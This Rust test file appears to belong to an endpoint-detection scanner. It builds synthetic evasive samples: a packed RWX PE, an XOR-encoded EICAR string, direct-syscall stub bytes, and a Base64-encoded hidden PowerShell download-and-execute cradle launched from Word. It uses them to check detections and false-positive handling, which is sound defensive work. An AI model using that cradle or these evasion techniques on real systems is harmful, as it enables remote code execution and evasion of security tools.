use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine;
use core_scanner::anti_evasion_tracker::{BehaviorEventKind, StatefulBehaviorTracker};
use core_scanner::deobfuscator;
use core_scanner::fuzzy_hash::{compute_fuzzy_hash, compute_imphash, fuzzy_similarity};
use core_scanner::matcher;
use core_scanner::memory_scanner;
use core_scanner::pe_inspector;
use core_scanner::policy::{AllowlistEntry, AuthenticodeInfo, EdrPolicy};
use core_scanner::process_shield::{evaluate_process_behavior, AnomalyVerdict, ProcessContext};
use core_scanner::risk_scoring::{signal, RiskVerdict, ThreatAssessment};
use core_scanner::scan_directory_with_progress;
use std::fs;
use std::path::PathBuf;
use std::time::{Instant, SystemTime, UNIX_EPOCH};

fn unique_temp_dir(label: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("sentinel_edr_val_{label}_{nanos}"));
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

fn synthetic_evasive_pe_rwx_upx() -> Vec<u8> {
    // Minimal PE32+ header + 1 RWX section named "UPX0" with RawSize << VirtualSize and high entropy body
    let mut buf = vec![0u8; 0x2400];
    buf[0..2].copy_from_slice(b"MZ");
    buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());

    let pe = 0x80usize;
    buf[pe..pe + 4].copy_from_slice(b"PE\0\0");
    buf[pe + 4..pe + 6].copy_from_slice(&0x8664u16.to_le_bytes()); // x64
    buf[pe + 6..pe + 8].copy_from_slice(&1u16.to_le_bytes()); // 1 section
    buf[pe + 20..pe + 22].copy_from_slice(&240u16.to_le_bytes()); // optional header size

    let opt = pe + 24;
    buf[opt..opt + 2].copy_from_slice(&0x020Bu16.to_le_bytes()); // PE32+
    buf[opt + 16..opt + 20].copy_from_slice(&0x1000u32.to_le_bytes()); // AddressOfEntryPoint

    let sec = opt + 240;
    buf[sec..sec + 4].copy_from_slice(b"UPX0");
    buf[sec + 8..sec + 12].copy_from_slice(&0x40000u32.to_le_bytes()); // VirtualSize = 256 KB
    buf[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
    buf[sec + 16..sec + 20].copy_from_slice(&0x2000u32.to_le_bytes()); // SizeOfRawData = 8 KB (mismatch vs 256 KB)
    buf[sec + 20..sec + 24].copy_from_slice(&0x0400u32.to_le_bytes()); // PointerToRawData
    // IMAGE_SCN_MEM_EXECUTE (0x20000000) | IMAGE_SCN_MEM_WRITE (0x80000000)
    buf[sec + 36..sec + 40].copy_from_slice(&0xA000_0020u32.to_le_bytes());

    // Fill raw section with uniform high-entropy LCG bytes (entropy ~ 7.9+)
    let mut state: u32 = 0x1357_2468;
    for b in &mut buf[0x400..0x2400] {
        state = state.wrapping_mul(1664525).wrapping_add(1013904223);
        *b = (state >> 24) as u8;
    }
    buf
}

#[test]
fn test_evasion_simulations_pe_xor_b64_syscall_memory() {
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let rules = matcher::load_rules(&rules_dir).expect("load compiled YARA-X rules");

    // 1. Evasive packed PE (UPX0 + RWX + high entropy + raw/virtual mismatch + stripped imports)
    let pe_bytes = synthetic_evasive_pe_rwx_upx();
    let pe_report = pe_inspector::analyze_pe_bytes(&pe_bytes).expect("parse synthetic PE");
    assert!(!pe_report.rwx_sections.is_empty());
    assert!(!pe_report.size_mismatch_sections.is_empty());
    assert!(pe_report.has_upx_markers);
    assert!(pe_report.has_stripped_imports);
    assert!(pe_report.overall_entropy > 7.2);

    // 2. XOR-obfuscated EICAR payload caught via pre-scan deobfuscation + scan_directory_with_progress
    let dir = unique_temp_dir("evasion");
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    let xor_key = 0x5Au8;
    let xor_blob: Vec<u8> = eicar.iter().map(|b| b ^ xor_key).collect();
    let xor_file = dir.join("staged_xor_payload.bin");
    fs::write(&xor_file, &xor_blob).expect("write xor payload");

    let evasive_pe_file = dir.join("packed_stub.exe");
    fs::write(&evasive_pe_file, &pe_bytes).expect("write packed pe");

    let decoded = deobfuscator::run_pre_scan_deobfuscation(&xor_blob);
    assert!(
        decoded.iter().any(|d| d.payload.windows(5).any(|w| w == b"EICAR")),
        "XOR crib recovery should reveal inner EICAR marker"
    );

    let report = scan_directory_with_progress(&dir, &rules_dir, |_, _| {}).expect("directory scan");
    assert_eq!(report.files_scanned, 2);
    assert!(
        report.findings.iter().any(|f| f.path.contains("staged_xor_payload.bin") && f.confidence_score >= 70),
        "XOR obfuscated file must score Malicious via pre-scan deobfuscation: {:?}",
        report.findings
    );
    assert!(
        report.findings.iter().any(|f| f.path.contains("packed_stub.exe") && f.confidence_score >= 70),
        "Synthetic packed RWX PE must score Malicious: {:?}",
        report.findings
    );

    // 3. LOLBin lineage + nested Base64 PowerShell cradle
    let ps_cmd = "powershell.exe -NoP -w hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/stage.ps1')";
    let utf16: Vec<u8> = ps_cmd.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    let b64_inner = B64.encode(&utf16);
    let ctx = ProcessContext {
        pid: 4444,
        ppid: Some(1111),
        name: "powershell.exe".into(),
        parent_name: "winword.exe".into(),
        exe_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
        cmd: format!("powershell.exe -EncodedCommand {b64_inner}"),
        is_signed: true,
    };
    let verdicts = evaluate_process_behavior(&ctx, false, Some(&rules));
    assert!(verdicts.iter().any(|v| matches!(v, AnomalyVerdict::SuspiciousParentChild { .. })));
    assert!(verdicts.iter().any(|v| matches!(v, AnomalyVerdict::SuspiciousCommandLine { .. })));

    // 4. In-memory Reflective PE + Direct Syscall stub bytes via YARA-X (2 syscall stubs: NtAllocateVirtualMemory + NtProtectVirtualMemory)
    let mut mem_buf = pe_bytes.clone();
    // Append x64 Hell's Gate direct syscall stubs: mov r10, rcx; mov eax, <ssn>; syscall; ret
    mem_buf.extend_from_slice(&[0x4C, 0x8B, 0xD1, 0xB8, 0x18, 0x00, 0x00, 0x00, 0x0F, 0x05, 0xC3]);
    mem_buf.extend_from_slice(&[0x4C, 0x8B, 0xD1, 0xB8, 0x50, 0x00, 0x00, 0x00, 0x0F, 0x05, 0xC3]);
    let mem_findings = memory_scanner::scan_memory_buffer_with_rules(&mem_buf, Some(&rules));
    assert!(
        mem_findings.iter().any(|f| f.matched_rule.as_deref() == Some("Evasion_Direct_Syscall_Stub")),
        "Direct syscall stub must match YARA-X anti-evasion rule: {:?}",
        mem_findings
    );

    // 5. Fuzzy hashing + Imphash mutation clustering
    let imports = vec![
        ("kernel32.dll".into(), "VirtualAlloc".into()),
        ("kernel32.dll".into(), "WriteProcessMemory".into()),
        ("kernel32.dll".into(), "CreateRemoteThread".into()),
    ];
    let imp = compute_imphash(&imports).expect("imphash");
    assert_eq!(imp.len(), 32);
    let f1 = compute_fuzzy_hash(&pe_bytes);
    let mut mutated_pe = pe_bytes.clone();
    mutated_pe[0x50] ^= 0xFF;
    let f2 = compute_fuzzy_hash(&mutated_pe);
    assert!(fuzzy_similarity(&f1, &f2) >= 70);

    // 6. Sleep-skipping 4-hour behavioral correlation
    let mut tracker = StatefulBehaviorTracker::new();
    let t0 = 1_700_000_000u64;
    tracker.record_event(777, t0, BehaviorEventKind::FileDrop { path: "C:\\Temp\\x.dll".into() });
    tracker.record_event(777, t0 + 1, BehaviorEventKind::ExtendedSleep { delay_ms: 45_000 });
    tracker.record_event(777, t0 + 1800, BehaviorEventKind::RwxAllocation { region_base: 0x140000000 });
    assert!(tracker.check_sleep_evasion_correlation(777, t0 + 1805).is_some());

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_false_positive_validation_and_allowlist_override() {
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let rules = matcher::load_rules(&rules_dir).expect("load rules");
    let mut policy = EdrPolicy::default();
    policy.allowlist.push(AllowlistEntry {
        kind: "directory".into(),
        value: r"C:\Users\dev\.rustup".into(),
        note: "Rust toolchain".into(),
    });

    // Benign Cargo / rustc build under non-strict mode
    let rustc_ctx = ProcessContext {
        pid: 8001,
        ppid: Some(8000),
        name: "rustc.exe".into(),
        parent_name: "cargo.exe".into(),
        exe_path: r"C:\Users\dev\.rustup\toolchains\stable\bin\rustc.exe".into(),
        cmd: "rustc --crate-name core_scanner --edition 2021".into(),
        is_signed: true,
    };
    assert!(evaluate_process_behavior(&rustc_ctx, false, Some(&rules)).is_empty());

    // Signed Microsoft MSBuild from Visual Studio under normal mode + publisher allowlist
    let msbuild_ctx = ProcessContext {
        pid: 8002,
        ppid: Some(8000),
        name: "msbuild.exe".into(),
        parent_name: "devenv.exe".into(),
        exe_path: r"C:\Program Files\Microsoft Visual Studio\2022\BuildTools\MSBuild\Current\Bin\MSBuild.exe".into(),
        cmd: r"MSBuild.exe G:\workspace\app.sln /p:Configuration=Release".into(),
        is_signed: true,
    };
    assert!(evaluate_process_behavior(&msbuild_ctx, false, Some(&rules)).is_empty());

    let ms_auth = AuthenticodeInfo {
        is_signed: true,
        trust_verified: true,
        publisher: Some("Microsoft Corporation".into()),
    };
    let is_ms_allowed = policy.is_allowlisted(Some(std::path::Path::new(&msbuild_ctx.exe_path)), None, Some(&ms_auth));
    assert!(is_ms_allowed);

    // Benign Valve anti-cheat runtime under allowlist must not false-positive on soft signals,
    // yet hard exploit signals STILL trigger Malicious!
    let soft_game_assessment = ThreatAssessment::evaluate(
        vec![signal("PE_HIGH_ENTROPY", 35, "DRM / packed anti-cheat binary")],
        true,
    );
    assert_eq!(soft_game_assessment.verdict, RiskVerdict::Clean);

    let compromised_assessment = ThreatAssessment::evaluate(
        vec![signal("PROCESS_HOLLOWING", 85, "Entry point divergence")],
        true,
    );
    assert_eq!(compromised_assessment.verdict, RiskVerdict::Malicious);
}

#[test]
fn test_scan_latency_profile_bounded_throughput() {
    let rules_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let dir = unique_temp_dir("perf");

    // Generate 100 clean small files to verify rapid bounded scan latency
    for i in 0..100 {
        let p = dir.join(format!("benign_doc_{i:03}.txt"));
        fs::write(&p, format!("Sentinel AV clean telemetry baseline record #{i}")).expect("write benign");
    }

    let start = Instant::now();
    let report = scan_directory_with_progress(&dir, &rules_dir, |_, _| {}).expect("perf scan");
    let elapsed = start.elapsed();

    assert_eq!(report.files_scanned, 100);
    assert_eq!(report.findings.len(), 0);
    // Keep scan fast (< 10s even on debug unoptimized builds)
    assert!(elapsed.as_secs() < 10, "100-file scan took unexpectedly long: {elapsed:?}");

    let _ = fs::remove_dir_all(&dir);
}
